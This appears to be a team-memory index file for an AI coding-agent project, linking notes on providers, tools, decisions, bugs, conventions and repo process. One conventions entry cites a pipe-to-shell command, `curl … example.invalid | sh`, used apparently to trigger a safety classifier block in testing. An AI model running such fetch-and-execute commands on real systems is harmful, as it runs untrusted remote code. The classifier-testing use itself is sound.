# Team Memory

> Coding gotchas live in `.claudin/rules/`; this index holds state, decisions, refs.

## Subjects
Read a subject's index before working in it; it lists every memory there, decisions and bugs included.
- [Providers](providers/MEMORY.md) — presets, wire protocols, OAuth logins, model catalogs
- [Memory](memory/MEMORY.md) — memdir, dream, extraction, team memory, indexes
- [Tools](tools/MEMORY.md) — Patch, Bash, Read, Git, WaitFor, RunTests and their gates
- [Agent](agent/MEMORY.md) — the loop, prompts, cache prefix, compaction, sub-agents
- [TUI](tui/MEMORY.md) — Ink rendering, transcript UI, diff viewer, terminal glyphs
- [Release](release/MEMORY.md) — build, binaries, packaging, dependabot audits
- [Censuses](censuses/MEMORY.md) — dated token, tool-error and cache censuses
- [Benches](benches/MEMORY.md) — A/B benches, the levers measured, bench traps
- [References](references/MEMORY.md) — sibling forks, captures, wire diffs, external docs
- [Dead code](deadcode/MEMORY.md) — removal rounds 1-5, the removal rules, the three CI gates, the unreachable-code inventory

## Decisions
- Ports: [Plandex](decisions/plandex-ports.md) · [CC 2.1.321](decisions/cc-2-1-321-parity-limits.md) · [CC 2.1.323](decisions/cc-2-1-323-commands-port.md) · [opencode MCP #372](decisions/opencode-mcp-ports.md) · [MCP v2 #373](decisions/mcp-2026-07-28.md)
- [Sibling round 11-12](decisions/sibling-ports-2026-11.md) — 10 inherited bugs
- [All 94 upstream flag gates removed (09-25)](decisions/upstream-flag-gates-removed-claudin-killswitches.md) — 6 `CLAUDIN_*` killswitches
- [Seven catch-all dirs retired](decisions/reorg-catch-all-dirs-retired.md) — 15 slices
- [Explore agent: removed 08-18, back ON 09-25](decisions/explore-agent-removed.md) — calls −29%, wall +30%
- [Essential-traffic privacy level by default](decisions/anthropic-startup-traffic-disabled-default.md) — 0 startup requests
- [code-review-graph — REJECTED 08-08](decisions/code-review-graph-evaluated-rejected.md) — loses to the diff
- [De-fingerprinting round (08-15)](decisions/defingerprinting-branch-2026-08.md) — env clusters move as units

## Bugs
- [Docker panel stopped for good after 60 min idle](bugs/container-panel-watcher-never-restarts-after-idle.md) — fixed 12-05
- [Leftover-adoption tests fail on local main (11-01)](bugs/leftover-adoption-tests-fail-on-local-main.md) — CI green
- [Full `bun test` on local main: 82 fails (11-30)](bugs/full-suite-local-main-fails-2026-11-30.md) — gone 12-01
- [The missing-module stub's default is TRUTHY](bugs/missing-module-stub-makes-dead-things-look-alive.md) — `claudin install` broken
- [systemPrompt.main.txt regen captures harness text](bugs/systemprompt-snapshot-harness-drift.md) — diff vs source
- Pinned, not fixed: [09-20 sleep N, rules resurrect](bugs/latent-bugs-pinned-not-fixed.md) · [WebSocket 10-17](bugs/websocket-sites-latent-bugs.md) · [MCP cover 11-27](bugs/mcp-latent-bugs-pinned-2026-11-27.md)
- [memory-turn-by-turn RSS bench flakes under full bun test](bugs/memory-turn-by-turn-bench-flaky-full-suite.md) — re-run alone
- [stream-json prints each assistant event twice](bugs/stream-json-duplicate-assistant-events.md) — benches dedupe by uuid
- [Team path tests miss symlinks and case variants](bugs/team-path-symlink-case-gap.md) — they get the private carve-out
- [Incremental bun install misses nested deps](bugs/incremental-bun-install-misses-nested-deps.md) — `bun install --force`
- FIXED: [sub-agents ran on the parent model](bugs/subagents-ran-on-parent-model.md)

## Docs
- [Docs site claudiolabs.ai is outside this repo](docs/claudiolabs-docs-site.md) — extensionless URLs
- [Agent messaging tech doc](docs/agent-messaging-tech-doc.md) — docs/tech/agent-messaging

## Conventions
- [Coding gotchas go in .claudin/rules/, not team memory](coding-gotchas-go-in-rules-not-memory.md)
- [Appended nudges: zero adoption](tool-result-nudges-benched-zero-adoption.md) — fix the refusal; more steering benches in benches/
- [AGENTS.md documents the repo, never Claudin-only behavior](agents-md-excludes-claudin-only-behavior.md) — killswitches in headers
- [Keep repo steering out of always-on context](dogfood-without-repo-steering.md) — verify from scratch cwd
- [break-probe is the committed break-and-restore harness](break-probe-harness.md) — nothing red is the finding
- [Trigger an auto-mode classifier block live](auto-mode-classifier-live-block-trigger.md) — `curl … example.invalid | sh`
- [claudin -c hijacks the session you are working in](headless-c-resumes-current-session.md) — verify from a throwaway cwd
- [A tree-wide rewrite updates artifacts, not their producers](mechanical-rewrites-skip-producers.md) — grep generators after a move
- [TypeScript 7 here has no classic compiler API](typescript-7-no-classic-compiler-api.md)
- Worktree agents: [stale base](audit-agent-worktree-sees-committed-head.md) · [edits leak to main](worktree-agent-edits-leak-to-main-checkout.md) — pin the SHA
- [Public copy: no "fork of Claude Code"](public-docs-product-not-fork-framing.md) — one slim non-affiliation line
- No rule covers: [ProviderManager](providermanager-tui-tests-fail-non-tty.md) · [CI leaks](full-suite-in-ci-portability.md)

## Repo health
- [tsc --noEmit reached ZERO (08-13)](typecheck-backlog-shape.md) — the ratchet's fingerprint trap
- [knip's "unused export" is not "unused"](knip-unused-export-is-not-unused.md) — `bun run build` is the gate
- FIXED: [sync-plugin hang #57](headless-sync-plugin-install-broken-import.md)

## Roadmap & major features
- [Giant-file split recipe](tier3-file-split-roadmap.md) — done 09-20 · [history](tier3-file-split-history.md)
- [PR #129's code vanished from main](pr-129-lost-to-force-push.md) — recover via refs/pull/N/head
- [Product roadmap 2026-07](roadmap-2026-07.md) — R1–R5; R3 done · [tokens](token-efficiency-roadmap.md)
- [Rule files have FOUR silent failure modes](rule-files-four-silent-failure-modes.md) — inert `paths:`, wrong facts, map drift
- [Dev-tooling token roadmap 2026-08](dev-tooling-token-roadmap.md) — D1 D2 D5 done; D3, D4 open
- [/create bundled skill](create-skill-bundled-pr.md) — loader gotchas
- Typecheck shape: [t0 param → TS7006, count sites (403)](react-compiler-props-param-typing.md) · [107 TS2307, all-`any` .d.ts on purpose](missing-subsystems-retired-by-all-any-declarations.md)

## Repo process
- [Plans dir project-local + hardened](plans-dir-project-local-hardening.md) — realpath check, 0700
- [PRs go to GitHub via gh](repo-prs-github-via-gh.md) — the Gitea + tea flow is gone
- [main's GitHub ruleset](main-branch-ruleset-protection.md) — admin bypass

## Archives
- Devin RE [ARCHIVED 06-12](../../../docs/tech/devin-provider/README.md)
